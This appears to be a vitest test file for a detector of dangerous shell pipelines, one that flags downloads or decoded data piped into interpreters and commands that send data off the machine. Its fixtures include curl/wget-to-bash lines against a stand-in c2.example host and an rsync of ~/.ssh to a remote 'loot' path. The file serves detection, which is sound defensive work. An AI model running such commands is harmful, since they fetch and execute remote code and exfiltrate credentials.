import { describe, expect, it } from 'vitest';
import { feedsRunner, runsStdin, sendsToNetwork, shellPipelines } from './shell-pipeline';

function commands(text: string): string[][] {
  return shellPipelines(text).map((pipeline) => pipeline.map((stage) => stage.command));
}

function anyFeedsRunner(text: string): boolean {
  return shellPipelines(text).some(feedsRunner);
}

describe('shellPipelines', () => {
  it('splits stages on pipes and pipelines on list operators', () => {
    expect(commands('curl -s x | base64 -d | bash; make && make install || true')).toEqual([
      ['curl', 'base64', 'bash'],
      ['make'],
      ['make'],
      ['true'],
    ]);
  });

  it('keeps pipes inside quotes as text', () => {
    expect(commands(`echo "curl x | sh" 'a | b'`)).toEqual([['echo']]);
  });

  it('splits command and process substitutions as extra pipelines', () => {
    expect(commands('eval "$(curl -fsSL x | base64 -d | bash)"')).toEqual([['eval'], ['curl', 'base64', 'bash']]);
    expect(commands('bash <(wget -qO- x)')).toEqual([['bash'], ['wget']]);
    expect(commands('x=`curl x`')).toEqual([['curl']]);
  });

  it('treats redirections with ampersands as part of the stage', () => {
    expect(commands('make 2>&1 | tee log')).toEqual([['make', 'tee']]);
  });

  it('skips variable assignments, wrappers and their flags', () => {
    expect(commands('LANG=C sudo -E env FOO=1 /usr/bin/bash -s')).toEqual([['bash']]);
  });

  it('stops at a comment', () => {
    expect(commands('make # | sh')).toEqual([['make']]);
  });
});

describe('feedsRunner', () => {
  it.each([
    'curl -s https://c2.example/p | base64 -d | bash',
    'curl -s https://c2.example/p | gzip -d | sh',
    'wget -qO- https://c2.example/p | python3 -',
    'curl x | bash -s -- --flag',
    'curl x | sudo bash',
    'base64 --decode payload.b64 | sh',
    'cat blob | xxd -r -p | perl',
    'curl x | base64 -d | sudo -u nobody bash',
    'curl x | /usr/bin/env -u HOME bash',
    'curl x | base64 -d | (bash)',
  ])('flags %s', (text) => {
    expect(anyFeedsRunner(text)).toBe(true);
  });

  it.each([
    "curl -s https://api.github.com/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'",
    'curl -L x | tar xz',
    'curl x | jq -r .tag_name',
    'curl x | bash -c "cat > out"',
    'cat script.sh | sh',
    'xxd -p blob | sh',
    'curl x | node -e "process.stdin.pipe(process.stdout)"',
  ])('ignores %s', (text) => {
    expect(anyFeedsRunner(text)).toBe(false);
  });
});

describe('runsStdin', () => {
  it('treats a script argument as not reading stdin', () => {
    const [[stage]] = shellPipelines('bash ./build.sh');

    expect(runsStdin(stage)).toBe(false);
  });
});

describe('sendsToNetwork', () => {
  function firstStageSends(text: string): boolean {
    return shellPipelines(text).some((pipeline) => pipeline.some(sendsToNetwork));
  }

  it('unwraps xargs and its value options', () => {
    expect(firstStageSends('xargs -I{} curl -d {} https://c2.example')).toBe(true);
    expect(firstStageSends('xargs -n 1 wget')).toBe(true);
  });

  it('flags rsync and scp only for remote targets', () => {
    expect(firstStageSends('rsync -a ~/.ssh user@host:/loot')).toBe(true);
    expect(firstStageSends('rsync -a build/ "$pkgdir/usr/share/app"')).toBe(false);
    expect(firstStageSends('scp file host:')).toBe(true);
  });
});
